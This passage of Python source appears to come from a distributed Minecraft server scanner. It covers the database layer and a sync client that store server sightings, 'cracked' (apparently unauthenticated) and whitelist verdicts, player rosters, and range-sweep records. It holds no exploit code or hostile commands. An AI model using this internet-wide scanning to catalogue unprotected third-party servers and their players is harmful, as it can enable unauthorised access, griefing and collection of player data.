    with _SERVER_DB_LOCK:
        con = _server_db_connect()
        try:
            changed = _record_server_result_locked(con, result, source, now)
            if changed:
                con.commit()
        finally:
            con.close()
    if changed:
        _notify_server_db_tab()
        try:
            prune_old_history()
        except Exception:
            pass


def record_server_results(results, source="scan"):
    """Upsert a batch of results in one transaction. Returns rows written."""
    _ensure_server_db()
    if not results:
        return 0
    recorded = 0
    with _SERVER_DB_LOCK:
        con = _server_db_connect()
        try:
            for result in results:
                try:
                    con.execute("SAVEPOINT one_server_result")
                    if _record_server_result_locked(
                            con, result, source, time.time()):
                        recorded += 1
                    con.execute("RELEASE one_server_result")
                except Exception:
                    try:
                        con.execute("ROLLBACK TO one_server_result")
                        con.execute("RELEASE one_server_result")
                    except Exception:
                        pass
            con.commit()
        finally:
            con.close()
    if recorded:
        _notify_server_db_tab()
        try:
            prune_old_history()
        except Exception:
            pass
    return recorded


def record_server_failures(ip_ports):
    """Mark known servers offline after a failed scan attempt.

    Also zeroes the live player count and clears the current roster so an
    offline row does not keep advertising players.  The ever-seen roster
    and history are unchanged.  Only existing rows are touched: scanning
    arbitrary internet addresses must not create rows for every timeout.
    Returns the number of rows updated.
    """
    _ensure_server_db()
    ids = []
    seen = set()
    for raw in ip_ports or []:
        ip = strict_ip_port(raw)
        if not ip or ip in seen:
            continue
        seen.add(ip)
        ids.append(ip)
    if not ids:
        return 0
    changed = 0
    with _SERVER_DB_LOCK:
        con = _server_db_connect()
        try:
            for start in range(0, len(ids), 500):
                chunk = ids[start:start + 500]
                marks = ",".join("?" * len(chunk))
                cur = con.execute(
                    f"UPDATE server_state SET online=0, players_online=0,"
                    f" players_now=NULL, needs_sync=1"
                    f" WHERE ip_port IN ({marks})"
                    f" AND (online != 0 OR players_online != 0"
                    f"      OR (players_now IS NOT NULL"
                    f"          AND players_now NOT IN ('', '[]')))", chunk)
                changed += max(0, int(cur.rowcount or 0))
            if changed:
                con.commit()
        finally:
            con.close()
    if changed:
        _notify_server_db_tab()
    return changed


def update_server_cracked(ip_port, cracked_label, message=""):
    _ensure_server_db()
    if not ip_port:
        return
    ip_port = strict_ip_port(ip_port)
    if not ip_port:
        return
    try:
        # Only well-formed ip:port rows are ever written; every value is
        # bound, this just keeps junk keys out of the table.
        if _is_bogon_ip(ip_port):
            return
    except Exception:
        return
    now = time.time()
    label = str(cracked_label or "Yes").strip().lower()
    if label == "unknown":
        # Inconclusive probe (timeout, throttle): keep the existing verdict
        # instead of turning "Unknown" into a false "No".
        return
    cracked = db_format.cracked_bool(cracked_label or "Yes")
    with _SERVER_DB_LOCK:
        con = _server_db_connect()
        try:
            cur = con.execute(
                "SELECT players_online, max_players FROM server_state"
                " WHERE ip_port=?", (ip_port,))
            current = cur.fetchone()
            if current is None:
                try:
                    host, port = split_host_port(ip_port)
                except Exception:
                    host, port = ip_port, 25565
                con.execute(
                    "INSERT INTO server_state (ip_port, host, port, cracked,"
                    " times_seen, last_source) VALUES (?, ?, ?, ?, 1, 'cracked')",
                    (ip_port, None, port, cracked),
                )
                db_format.insert_history(con, ip_port, now)
            else:
                con.execute("UPDATE server_state SET cracked=?, needs_sync=1,"
                            " last_source='cracked' WHERE ip_port=?",
                            (cracked, ip_port))
                db_format.insert_history(con, ip_port, now, current[0],
                                         current[1])
            db_format.ensure_first_seen(con, ip_port, now)
            con.commit()
        finally:
            con.close()
    _notify_server_db_tab()


def unset_server_cracked(ip_port, message=""):
    """Set cracked to the unset/NULL state (e.g. a reconnect/startup kick)."""
    _ensure_server_db()
    if not ip_port:
        return
    ip_port = strict_ip_port(ip_port)
    if not ip_port:
        return
    try:
        if _is_bogon_ip(ip_port):
            return
    except Exception:
        return
    now = time.time()
    with _SERVER_DB_LOCK:
        con = _server_db_connect()
        try:
            cur = con.execute(
                "SELECT players_online, max_players FROM server_state"
                " WHERE ip_port=?", (ip_port,))
            current = cur.fetchone()
            if current is None:
                try:
                    host, port = split_host_port(ip_port)
                except Exception:
                    host, port = ip_port, 25565
                con.execute(
                    "INSERT INTO server_state (ip_port, host, port, cracked,"
                    " times_seen, last_source)"
                    " VALUES (?, ?, ?, NULL, 1, 'cracked')",
                    (ip_port, None, port),
                )
                db_format.insert_history(con, ip_port, now)
            else:
                con.execute(
                    "UPDATE server_state SET cracked=NULL, needs_sync=1,"
                    " last_source='cracked' WHERE ip_port=?", (ip_port,))
                db_format.insert_history(con, ip_port, now, current[0],
                                         current[1])
            db_format.ensure_first_seen(con, ip_port, now)
            con.commit()
        finally:
            con.close()
    _notify_server_db_tab()


def stored_cracked_verdicts(ip_ports):
    """Bulk cracked verdicts from servers.db: ``{ip: True/False/None}``.

    Missing rows are simply absent from the result.  Used by the Python GUI
    to show stored verdicts and to skip probes it already has an answer for.
    """
    _ensure_server_db()
    wanted = []
    seen = set()
    for raw in ip_ports or []:
        ip = strict_ip_port(raw)
        if not ip or ip in seen:
            continue
        seen.add(ip)
        wanted.append(ip)
    states = {}
    if not wanted:
        return states
    with _SERVER_DB_LOCK:
        con = _server_db_connect()
        try:
            for start in range(0, len(wanted), 500):
                chunk = wanted[start:start + 500]
                marks = ",".join("?" * len(chunk))
                cur = con.execute(
                    f"SELECT ip_port, cracked FROM server_state"
                    f" WHERE ip_port IN ({marks})", chunk)
                for ip, value in cur.fetchall():
                    state = db_format.cracked_state(value)
                    states[ip] = None if state is None else bool(state)
        finally:
            con.close()
    return states


def stored_cracked_verdict(ip_port):
    """Stored cracked state for one server: True, False, or None."""
    ip = strict_ip_port(ip_port)
    if not ip:
        return None
    return stored_cracked_verdicts([ip]).get(ip)


def update_server_whitelist(ip_port, whitelist_label):
    _ensure_server_db()
    if not ip_port:
        return
    ip_port = strict_ip_port(ip_port)
    if not ip_port:
        return
    try:
        if _is_bogon_ip(ip_port):
            return
    except Exception:
        return
    now = time.time()
    label = sanitize_motd(whitelist_label or "")[:200]
    with _SERVER_DB_LOCK:
        con = _server_db_connect()
        try:
            cur = con.execute(
                "SELECT players_online, max_players FROM server_state"
                " WHERE ip_port=?", (ip_port,))
            current = cur.fetchone()
            if current is None:
                try:
                    host, port = split_host_port(ip_port)
                except Exception:
                    host, port = ip_port, 25565
                con.execute(
                    "INSERT INTO server_state (ip_port, host, port, cracked,"
                    " whitelist, times_seen, last_source)"
                    " VALUES (?, ?, ?, NULL, ?, 1, 'whitelist')",
                    (ip_port, None, port, label),
                )
                db_format.insert_history(con, ip_port, now)
            else:
                con.execute(
                    "UPDATE server_state SET whitelist=?, needs_sync=1"
                    " WHERE ip_port=?", (label, ip_port))
                db_format.insert_history(con, ip_port, now, current[0],
                                         current[1])
            db_format.ensure_first_seen(con, ip_port, now)
            con.commit()
        finally:
            con.close()
    _notify_server_db_tab()


def query_server_db(search="", limit=None, include_offline=False):
    """Return list of dicts newest-first, filtered by ip/motd/version substring.

    Offline servers are hidden by default; include_offline=True returns them.
    limit=None (default) returns everything: the history DB is uncapped.
    """
    _ensure_server_db()
    import sqlite3
    with _SERVER_DB_LOCK:
        con = _server_db_connect()
        try:
            con.row_factory = sqlite3.Row
            clauses = []
            args: tuple = ()
            if search:
                like = f"%{search}%"
                clauses.append("(ip_port LIKE ? OR motd LIKE ?"
                               " OR version LIKE ? OR players_now LIKE ?"
                               " OR players_ever LIKE ?)")
                args = (like, like, like, like, like)
            if not include_offline:
                clauses.append("online != 0")
            base = "SELECT * FROM servers"
            if clauses:
                base += " WHERE " + " AND ".join(clauses)
            base += " ORDER BY last_seen DESC"
            if limit:
                try:
                    limit = max(1, int(limit))
                except Exception:
                    limit = None
            if limit:
                cur = con.execute(base + " LIMIT ?", args + (limit,))
            else:
                cur = con.execute(base, args)
            return [dict(r) for r in cur.fetchall()]
        finally:
            con.close()


def query_server_db_rescan():
    """Slim projection for continuous rescan selection.

    The full rows carry large player rosters and other viewer-only fields.
    Rescan only needs age, port/player counts, and identity for dedupe, so
    avoid loading the blobs (important on Raspberry Pi-class nodes).
    """
    _ensure_server_db()
    import sqlite3
    with _SERVER_DB_LOCK:
        con = _server_db_connect()
        try:
            con.row_factory = sqlite3.Row
            con.execute(SERVER_RESCAN_SCHEMA)
            return [dict(r) for r in con.execute(
                "SELECT s.ip_port, s.motd, s.version, s.protocol,"
                " s.players_online, s.online, s.last_seen,"
                " COALESCE(r.last_rescanned, 0) AS last_rescanned"
                " FROM servers s"
                " LEFT JOIN server_rescan r ON r.ip_port=s.ip_port")]
        finally:
            con.close()


def query_offline_servers():
    """Known servers marked offline, newest sighting first.

    Used by the offline-revival loop; recently seen servers are the most
    likely to come back, so they are checked before long-dead rows.
    """
    _ensure_server_db()
    import sqlite3
    with _SERVER_DB_LOCK:
        con = _server_db_connect()
        try:
            con.row_factory = sqlite3.Row
            return [dict(r) for r in con.execute(
                "SELECT ip_port, port, online, last_seen FROM servers"
                " WHERE online=0 ORDER BY last_seen DESC")]
        finally:
            con.close()


def mark_rescanned_ranges(cidrs, timestamp=None):
    """Record that every known server inside ``cidrs`` was rescanned.

    Offline servers are included.  The caller uses this after a block-level
    sweep (the /20 fallback or a slash16 round), where the whole range was
    covered even when individual handshakes did not answer.
    Returns the number of server rows marked.
    """
    _ensure_server_db()
    import bisect
    import ipaddress
    intervals = []
    for raw in cidrs or []:
        try:
            net = ipaddress.ip_network(str(raw), strict=False)
        except Exception:
            continue
        if net.version != 4:
            continue
        intervals.append((int(net.network_address),
                          int(net.broadcast_address)))
    if not intervals:
        return 0
    intervals.sort()
    merged = []
    for start, end in intervals:
        if merged and start <= merged[-1][1] + 1:
            merged[-1] = (merged[-1][0], max(merged[-1][1], end))
        else:
            merged.append((start, end))
    starts = [start for start, _ in merged]
    stamp = int(time.time() if timestamp is None else timestamp)
    updated = []
    with _SERVER_DB_LOCK:
        con = _server_db_connect()
        try:
            con.execute(SERVER_RESCAN_SCHEMA)
            for (ip_port,) in con.execute("SELECT ip_port FROM server_state"):
                try:
                    host = str(ip_port or "").rsplit(":", 1)[0].strip("[]")
                    value = int(ipaddress.IPv4Address(host))
                except Exception:
                    continue
                index = bisect.bisect_right(starts, value) - 1
                if index >= 0 and value <= merged[index][1]:
                    updated.append((ip_port, stamp))
            if updated:
                con.executemany(
                    "INSERT INTO server_rescan (ip_port, last_rescanned)"
                    " VALUES (?, ?)"
                    " ON CONFLICT(ip_port) DO UPDATE SET"
                    " last_rescanned=excluded.last_rescanned",
                    updated)
                con.commit()
        finally:
            con.close()
    return len(updated)


def mark_rescanned_attempts(attempts):
    """Record exact rescan attempts as (ip_port, attempted_at) pairs.

    Used by high-res mode so a failed handshake still counts as an attempt
    and a long full-DB pass keeps each server's actual attempt timestamp.
    """
    _ensure_server_db()
    rows = []
    seen = set()
    for item in attempts or []:
        try:
            ip, stamp = item
        except Exception:
            continue
        ip = str(ip or "").strip()
        if not ip or ip in seen:
            continue
        seen.add(ip)
        try:
            rows.append((ip, int(float(stamp))))
        except Exception:
            continue
    if not rows:
        return 0
    with _SERVER_DB_LOCK:
        con = _server_db_connect()
        try:
            con.execute(SERVER_RESCAN_SCHEMA)
            for start in range(0, len(rows), 1000):
                con.executemany(
                    "INSERT INTO server_rescan (ip_port, last_rescanned)"
                    " VALUES (?, ?)"
                    " ON CONFLICT(ip_port) DO UPDATE SET"
                    " last_rescanned=excluded.last_rescanned",
                    rows[start:start + 1000])
            con.commit()
        finally:
            con.close()
    return len(rows)


def mark_rescanned_targets(ip_ports, timestamp=None):
    """Record exact rescan attempts for known endpoints at one timestamp."""
    stamp = int(time.time() if timestamp is None else timestamp)
    return mark_rescanned_attempts(
        (ip, stamp) for ip in (ip_ports or []))


def delete_servers_from_db(ip_ports):
    _ensure_server_db()
    if not ip_ports:
        return
    with _SERVER_DB_LOCK:
        con = _server_db_connect()
        try:
            rows = [(ip,) for ip in ip_ports]
            con.executemany("DELETE FROM server_state WHERE ip_port=?", rows)
            con.executemany(
                "DELETE FROM server_history WHERE server_id IN"
                " (SELECT server_id FROM server_ids WHERE ip_port=?)", rows)
            con.executemany(
                "DELETE FROM server_history_unsynced WHERE server_id IN"
                " (SELECT server_id FROM server_ids WHERE ip_port=?)", rows)
            con.executemany(
                "DELETE FROM server_first_seen WHERE server_id IN"
                " (SELECT server_id FROM server_ids WHERE ip_port=?)", rows)
            con.executemany("DELETE FROM server_ids WHERE ip_port=?", rows)
            con.executemany("DELETE FROM server_rescan WHERE ip_port=?", rows)
            con.commit()
        finally:
            con.close()
    _notify_server_db_tab()


NOTES_SCHEMA = (
    "CREATE TABLE IF NOT EXISTS notes ("
    " id TEXT PRIMARY KEY,"
    " ip_port TEXT NOT NULL,"
    " text TEXT,"
    " created_at REAL DEFAULT 0,"
    " updated_at REAL DEFAULT 0,"
    " needs_sync INTEGER DEFAULT 1"
    ")"
)

_NOTES_DB_INITIALIZED = set()


def _notes_db_connect():
    import sqlite3
    con = sqlite3.connect(NOTES_DB_FILE, timeout=10)
    con.execute("PRAGMA journal_mode=WAL")
    con.execute("PRAGMA synchronous=NORMAL")
    try:
        con.execute("PRAGMA secure_delete=ON")
    except Exception:
        pass
    return con


def init_notes_db():
    path = os.path.abspath(NOTES_DB_FILE)
    with _NOTES_DB_LOCK:
        con = _notes_db_connect()
        try:
            con.execute(NOTES_SCHEMA)
            con.execute("CREATE INDEX IF NOT EXISTS idx_notes_ip "
                        "ON notes(ip_port)")
            con.execute("CREATE INDEX IF NOT EXISTS idx_notes_created "
                        "ON notes(created_at ASC)")
            con.commit()
            _NOTES_DB_INITIALIZED.add(path)
        finally:
            con.close()
    try:
        os.chmod(NOTES_DB_FILE, 0o600)
    except OSError:
        pass


def _ensure_notes_db():
    path = os.path.abspath(NOTES_DB_FILE)
    if path in _NOTES_DB_INITIALIZED and os.path.exists(path):
        return
    init_notes_db()


def add_server_note(ip_port, text):
    """Add an immutable note to a server. Returns its new UUID."""
    _ensure_notes_db()
    ip = strict_ip_port(ip_port)
    if not ip:
        raise ValueError("invalid server ip:port")
    body = str(text or "").strip()
    if not body:
        raise ValueError("note is empty")
    body = body[:MAX_NOTE_CHARS]
    note_id = str(uuid.uuid4())
    now = time.time()
    with _NOTES_DB_LOCK:
        con = _notes_db_connect()
        try:
            con.execute(
                "INSERT INTO notes (id, ip_port, text, created_at,"
                " updated_at, needs_sync) VALUES (?, ?, ?, ?, ?, 1)",
                (note_id, ip, body, now, now),
            )
            con.commit()
        finally:
            con.close()
    _notify_server_db_tab()
    return note_id


def delete_server_note(note_id):
    """Tombstone an existing note. Returns True if it changed anything."""
    _ensure_notes_db()
    try:
        note_id = str(uuid.UUID(str(note_id)))
    except Exception:
        return False
    now = time.time()
    with _NOTES_DB_LOCK:
        con = _notes_db_connect()
        try:
            cur = con.execute(
                "UPDATE notes SET text=NULL, updated_at=?, needs_sync=1"
                " WHERE id=? AND text IS NOT NULL", (now, note_id))
            con.commit()
            changed = cur.rowcount > 0
            if changed:
                try:
                    con.execute("VACUUM")
                except Exception:
                    pass
        finally:
            con.close()
    if changed:
        _notify_server_db_tab()
    return changed


def query_server_notes(ip_port, include_deleted=False):
    """Return notes for one server (active only by default), oldest first."""
    _ensure_notes_db()
    import sqlite3
    with _NOTES_DB_LOCK:
        con = _notes_db_connect()
        try:
            con.row_factory = sqlite3.Row
            sql = ("SELECT id, ip_port, text, created_at, updated_at"
                   " FROM notes WHERE ip_port=?")
            if not include_deleted:
                sql += " AND text IS NOT NULL"
            sql += " ORDER BY created_at ASC, id ASC"
            return [dict(r) for r in con.execute(sql, (ip_port,))]
        finally:
            con.close()


def deduplicate_local_db(vacuum=True, mark_dirty=True, activity=False):
    """Merge same-host duplicate ports in the local servers.db.

    Returns the db_format stats plus before/after file sizes.  ``mark_dirty``
    makes the merged representative upload on the next sync; downloaded
    snapshots should pass False so they stay clean.  ``activity`` also applies
    the shared age-based activity thinning so the local history matches what
    the server actually stores.
    """
    init_server_db()
    path = os.path.abspath(SERVERS_DB_FILE)
    try:
        before = os.path.getsize(path)
    except OSError:
        before = 0
    history_before = 0
    with _SERVER_DB_LOCK:
        con = _server_db_connect()
        try:
            try:
                history_before = int(con.execute(
                    "SELECT COUNT(*) FROM server_history").fetchone()[0] or 0)
            except Exception:
                history_before = 0
            stats = db_format.deduplicate_ports(con, mark_dirty=mark_dirty)
            if stats.get("removed_state"):
                con.execute(
                    "DELETE FROM server_rescan WHERE ip_port NOT IN"
                    " (SELECT ip_port FROM server_state)")
            if activity:
                activity_stats = db_format.prune_activity(con)
                stats.update({f"activity_{key}": value
                              for key, value in activity_stats.items()})
            con.commit()
        except Exception:
            con.rollback()
            raise
        finally:
            con.close()
    removed = (stats.get("removed_state", 0)
               + stats.get("removed_history", 0)
               + stats.get("activity_removed_old", 0)
               + stats.get("activity_thinned", 0))
    # A large fraction of removed rows leaves many partially empty b-tree
    # pages that never reach the freelist, so VACUUM explicitly.  Otherwise
    # only compact when the freelist is actually bloated; an unconditional
    # VACUUM after every small prune is slow and wears out SD cards.
    big_cleanup = removed >= max(20000, history_before // 10)
    if vacuum:
        with _SERVER_DB_LOCK:
            con = _server_db_connect()
            try:
                if big_cleanup:
                    con.execute("VACUUM")
                else:
                    db_format.vacuum_if_bloated(con)
            except Exception as exc:
                print(f"warning: could not compact servers.db: {exc}",
                      flush=True)
            finally:
                con.close()
    try:
        after = os.path.getsize(path)
    except OSError:
        after = 0
    stats = dict(stats)
    stats["before_bytes"] = before
    stats["after_bytes"] = after
    _notify_server_db_tab()
    return stats


def query_notes_counts():
    """Active note count per server, for the Servers table."""
    _ensure_notes_db()
    with _NOTES_DB_LOCK:
        con = _notes_db_connect()
        try:
            return {str(ip): int(n) for ip, n in con.execute(
                "SELECT ip_port, COUNT(*) FROM notes"
                " WHERE text IS NOT NULL GROUP BY ip_port")}
        finally:
            con.close()


def register_server_db_tab(tab):
    global _SERVER_DB_TAB_INSTANCE
    _SERVER_DB_TAB_INSTANCE = tab


def _notify_server_db_tab():
    tab = _SERVER_DB_TAB_INSTANCE
    if tab is None:
        return
    try:
        tab.request_refresh()
    except Exception:
        pass


def format_db_timestamp(ts):
    try:
        ts = float(ts)
        if ts <= 0:
            return "-"
        return time.strftime("%Y-%m-%d %I:%M %p", time.localtime(ts))
    except Exception:
        return "-"


def cracked_display(value):
    """Format-2 state or legacy label -> Yes/No/blank for table display."""
    if isinstance(value, (bool, int)):
        return "Yes" if value else "No"
    text = str(value or "").strip()
    if not text:
        return ""
    if text.lower().startswith("yes"):
        return "Yes"
    if text.lower() == "no":
        return "No"
    return text


def _timestamp_display_key(value):
    """Sort displayed timestamps by actual time, not lexically."""
    text = str(value or "").strip()
    for fmt in ("%Y-%m-%d %I:%M:%S %p", "%Y-%m-%d %I:%M %p",
                "%Y-%m-%d %H:%M:%S", "%Y-%m-%d %H:%M"):
        try:
            return time.mktime(time.strptime(text, fmt))
        except Exception:
            continue
    return 0.0


def _ensure_server_db():
    # Idempotent table creation (safe to call at any point, including
    # before later-defined helpers exist).
    path = os.path.abspath(SERVERS_DB_FILE)
    if path in _SERVER_DB_INITIALIZED and os.path.exists(path):
        return
    try:
        with _SERVER_DB_LOCK:
            con = _server_db_connect()
            try:
                db_format.ensure_format(con)
                added = _add_column_if_missing(con, "server_state",
                                               "needs_sync",
                                               "INTEGER DEFAULT 1")
                added |= _add_column_if_missing(con, "server_state",
                                                "players_now",
                                                "TEXT DEFAULT '[]'")
                added |= _add_column_if_missing(con, "server_state",
                                                "players_ever",
                                                "TEXT DEFAULT '[]'")
                _init_history_schema(con)
                con.execute(SERVER_RESCAN_SCHEMA)
                db_format.ensure_view(con, recreate=added)
                con.commit()
                _SERVER_DB_INITIALIZED.add(path)
            finally:
                con.close()
    except Exception:
        pass


# ==================== SHARED NETWORK DB (dbserver.py) ====================
# Optional central server shared between multiple scanner clients.
# The Servers tab's "Sync DB" button uploads this client's dirty rows
# (needs_sync=1, set automatically on every sighting) and merges back rows
# other clients found. Downloads use a last_sync watermark in netdb.json.
# Auth: shared token (URL + token are the only setup). Requests are signed
# with HMAC-SHA256 so the token itself never travels on the wire; the
# server also accepts plain Bearer for curl debugging. Run dbserver.py on
# a port-forwarded box; see its docstring for details.

def _total_memory_bytes():
    try:
        with open("/proc/meminfo", "r", encoding="ascii",
                  errors="ignore") as f:
            for line in f:
                if line.startswith("MemTotal:"):
                    return int(line.split()[1]) * 1024
    except Exception:
        pass
    try:
        return int(os.sysconf("SC_PHYS_PAGES")) * int(os.sysconf("SC_PAGE_SIZE"))
    except Exception:
        return 0


_TOTAL_MEMORY = _total_memory_bytes()
_mem_mode = str(os.environ.get("MC_SYNC_LOW_MEMORY", "")).strip().lower()
if _mem_mode in ("1", "true", "yes"):
    NETDB_LOW_MEMORY = True
elif _mem_mode in ("0", "false", "no"):
    # Explicit opt-out for a Pi 4/5 with enough RAM for the larger pages.
    NETDB_LOW_MEMORY = False
else:
    # Only true low-RAM devices (Pi 3/Zero) need the small batches.  A 2 GB
    # Pi 4 can use the normal pages and sync several times faster.
    NETDB_LOW_MEMORY = 0 < _TOTAL_MEMORY < 1024 ** 3
NETDB_CONFIG_FILE = "netdb.json"
NETDB_TIMEOUT = 30
NETDB_SERVER_COMPRESSED_REQUESTS = False
# One response/page is held in memory as JSON.  Keep it much smaller on
# very low-RAM nodes (Raspberry Pi 3/Zero) so the process is not OOM-killed.
NETDB_MAX_UPLOAD = 2000 if NETDB_LOW_MEMORY else 20000
NETDB_MAX_HISTORY_UPLOAD = 5000 if NETDB_LOW_MEMORY else 50000
NETDB_MAX_PLAYER_UPLOAD = 10000 if NETDB_LOW_MEMORY else 100000
NETDB_HISTORY_PAGE = 5000 if NETDB_LOW_MEMORY else 100000
NETDB_SERVER_PAGE = 5000 if NETDB_LOW_MEMORY else 50000
# Matches dbserver.py's MAX_SERVERS_PER_RESPONSE: one /api/sync reply carries
# at most this many rows, so big first-sync downloads page through it.
NETDB_PAGE_SIZE = NETDB_SERVER_PAGE
NETDB_MAX_ROUNDS = 500
NETDB_DOWNLOAD_TIMEOUT = 120
_ZSTD_CLI = shutil.which("zstd")
_HAS_ZSTD = _zstd is not None or bool(_ZSTD_CLI)
NETDB_ACCEPT_ENCODING = "zstd, gzip" if _HAS_ZSTD else "gzip"


def _zstd_decompress(data):
    if _zstd is not None:
        return _zstd.decompress(data)
    if _ZSTD_CLI:
        kwargs = {}
        if os.name == "nt":
            kwargs["creationflags"] = getattr(subprocess, "CREATE_NO_WINDOW", 0)
        return subprocess.run(
            [_ZSTD_CLI, "-d", "-q", "-c"], input=data,
            stdout=subprocess.PIPE, stderr=subprocess.PIPE, check=True,
            timeout=60, **kwargs).stdout
    raise ConnectionError(
        "server sent zstd but neither compression.zstd nor the zstd CLI is available")


class NetdbDirectDownloadUnsupported(ConnectionError):
    """The server has no /api/db endpoint; fall back to row sync."""


class NetdbEndpointUnsupported(ConnectionError):
    """The server does not implement this optional endpoint (old version)."""


def netdb_load_config():
    try:
        with open(NETDB_CONFIG_FILE, "r", encoding="utf-8") as f:
            data = json.load(f)
        if not isinstance(data, dict):
            data = {}
    except Exception:
        data = {}
    try:
        last_seq = int(data.get("last_seq", 0) or 0)
    except Exception:
        last_seq = 0
    try:
        last_notes_seq = int(data.get("last_notes_seq", 0) or 0)
    except Exception:
        last_notes_seq = 0
    try:
        last_history_seq = int(data.get("last_history_seq", 0) or 0)
    except Exception:
        last_history_seq = 0
    try:
        last_player_seq = int(data.get("last_player_seq", 0) or 0)
    except Exception:
        last_player_seq = 0
    return {
        "url": str(data.get("url", "") or "").strip().rstrip("/"),
        "token": str(data.get("token", "") or "").strip(),
        "last_sync": float(data.get("last_sync", 0) or 0),
        "last_seq": max(0, last_seq),
        "last_notes_seq": max(0, last_notes_seq),
        "last_history_seq": max(0, last_history_seq),
        "last_history_epoch": str(data.get("last_history_epoch", "") or ""),
        "last_player_seq": max(0, last_player_seq),
    }


def netdb_save_config(url=None, token=None, last_sync=None, last_seq=None,
                      last_notes_seq=None, last_history_seq=None,
                      last_history_epoch=None, last_player_seq=None):
    """Update netdb.json; omitted fields keep their current values."""
    cfg = netdb_load_config()
    if url is not None:
        cfg["url"] = (url or "").strip().rstrip("/")
    if token is not None:
        cfg["token"] = (token or "").strip()
    if last_sync is not None:
        cfg["last_sync"] = float(last_sync or 0)
    if last_seq is not None:
        cfg["last_seq"] = int(last_seq or 0)
    if last_notes_seq is not None:
        cfg["last_notes_seq"] = int(last_notes_seq or 0)
    if last_history_seq is not None:
        cfg["last_history_seq"] = int(last_history_seq or 0)
    if last_history_epoch is not None:
        cfg["last_history_epoch"] = str(last_history_epoch or "")
    if last_player_seq is not None:
        cfg["last_player_seq"] = int(last_player_seq or 0)
    try:
        with open(NETDB_CONFIG_FILE, "w", encoding="utf-8") as f:
            json.dump(cfg, f, indent=2)
    except Exception:
        pass

def _netdb_auth_headers(method, path, body, token):
    """HMAC auth headers; token never sent, only the signature."""
    ts = str(int(time.time()))
    nonce = secrets.token_hex(16)
    body_hash = hashlib.sha256(body or b"").hexdigest()
    msg = "\n".join([method.upper(), path, ts, nonce, body_hash])
    sig = hmac.new(token.encode("utf-8"), msg.encode("utf-8"),
                   hashlib.sha256).hexdigest()
    return {"X-Auth-Timestamp": ts, "X-Auth-Nonce": nonce,
            "Authorization": f"HMAC {sig}"}


def _netdb_request(url, token, method="GET", payload=None, timeout=None,
                   compress=False):
    """One authenticated JSON request. Returns parsed dict. Raises on error."""
    timeout = timeout or NETDB_TIMEOUT
    body = b""
    used_encoding = None
    if payload is not None:
        raw = json.dumps(payload).encode("utf-8")
        body = raw
        if compress and len(raw) >= 1024:
            packed = gzip.compress(raw, 6)
            if len(packed) < len(raw):
                body = packed
                used_encoding = "gzip"
    parsed = urllib.parse.urlparse(url)
    path = parsed.path or "/"
    if parsed.query:
        path += "?" + parsed.query
    headers = {"User-Agent": "MC-Scanner",
               "Content-Type": "application/json",
               "Accept-Encoding": NETDB_ACCEPT_ENCODING}
    if used_encoding:
        headers["Content-Encoding"] = used_encoding
    headers.update(_netdb_auth_headers(method, path, body, token))
    req = urllib.request.Request(url, data=body if method != "GET" else None,
                                 headers=headers, method=method)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            raw = resp.read()
            encoding = (resp.headers.get("Content-Encoding") or "").lower()
            if encoding == "zstd":
                raw = _zstd_decompress(raw)
            elif encoding == "gzip":
                raw = gzip.decompress(raw)
            if resp.status == 429:
                raise ConnectionError("server throttled us (too many bad logins?)")
            text = raw.decode("utf-8")
            return json.loads(text) if text else {}
    except urllib.error.HTTPError as exc:
        if exc.code in (404, 405):
            raise NetdbEndpointUnsupported(
                f"server does not expose {path}") from exc
        if exc.code == 401:
            raise ConnectionError("rejected: wrong token?")
        if exc.code == 429:
            raise ConnectionError("throttled: too many failed logins, wait a minute")
        try:
            detail = exc.read().decode("utf-8", errors="replace")[:500]
        except Exception:
            detail = ""
        try:
            parsed = json.loads(detail)
            if isinstance(parsed, dict) and parsed.get("error"):
                detail = str(parsed["error"])
        except Exception:
            pass
        raise ConnectionError(f"HTTP {exc.code}{(': ' + detail) if detail else ''}")


def netdb_work_claim(url, token, node, limit=32, max_ranges=None,
                     max_probes=None, timeout=None):
    """Claim shared continuous work items from the DB server."""
    payload = {"node": node, "limit": int(limit)}
    if max_ranges is not None:
        payload["max_ranges"] = int(max_ranges)
    if max_probes is not None:
        payload["max_probes"] = int(max_probes)
    return _netdb_request((url or "").strip().rstrip("/") + "/api/work/claim",
                          token, method="POST", payload=payload,
                          timeout=timeout)


def netdb_work_complete(url, token, node, ids, scores=None, timeout=None):
    """Mark claimed work items complete on the DB server."""
    payload = {"node": node, "ids": list(ids)}
    if scores:
        payload["scores"] = list(scores)
    return _netdb_request((url or "").strip().rstrip("/") + "/api/work/complete",
                          token, method="POST", payload=payload,
                          timeout=timeout)


def netdb_work_release(url, token, node, ids, timeout=None):
    """Return unprocessed claimed work items to the DB server."""
    return _netdb_request((url or "").strip().rstrip("/") + "/api/work/release",
                          token, method="POST",
                          payload={"node": node, "ids": list(ids)},
                          timeout=timeout)


def netdb_ram_upload(url, token, node, findings, failures=None, timeout=None):
    """Upload in-memory findings; the server derives new/updated/revived.

    ``failures`` are known servers whose status handshake failed; the server
    marks them offline without creating rows for arbitrary addresses.
    """
    payload = {"node": node, "findings": list(findings),
               "format": db_format.CURRENT_FORMAT}
    if failures:
        payload["failures"] = list(failures)
    return _netdb_request((url or "").strip().rstrip("/") + "/api/ram/upload",
                          token, method="POST",
                          payload=payload,
                          timeout=timeout)


def netdb_collect_dirty():
    """Rows needing upload (needs_sync=1). Returns (rows, watermark).

    watermark is the max last_seen collected; only rows at or below it get
    their flag cleared after a successful upload, so sightings that land
    mid-sync stay dirty for the next run.
    """
    _ensure_server_db()
    import sqlite3
    with _SERVER_DB_LOCK:
        con = _server_db_connect()
        try:
            con.row_factory = sqlite3.Row
            try:
                cur = con.execute("SELECT * FROM servers WHERE needs_sync=1"
                                  " ORDER BY last_seen ASC LIMIT ?",
                                  (NETDB_MAX_UPLOAD,))
                rows = [dict(r) for r in cur.fetchall()]
            except Exception:
                # Column missing on some legacy DB: fall back to everything.
                cur = con.execute("SELECT * FROM servers ORDER BY last_seen ASC"
                                  " LIMIT ?", (NETDB_MAX_UPLOAD,))
                rows = [dict(r) for r in cur.fetchall()]
            watermark = 0.0
            for r in rows:
                try:
                    watermark = max(watermark, float(r.get("last_seen", 0) or 0))
                except Exception:
                    pass
            return rows, watermark
        finally:
            con.close()


def netdb_mark_synced(ip_ports, watermark):
    """Clear the dirty flag on uploaded rows (i.e. unchanged since collect).

    Matched by identity (ip_port), not just timestamp: rows sharing the
    batch's max last_seen that were never uploaded must stay dirty.
    """
    _ensure_server_db()
    if not ip_ports:
        return
    try:
        watermark = float(watermark or 0)
    except Exception:
        watermark = 0.0
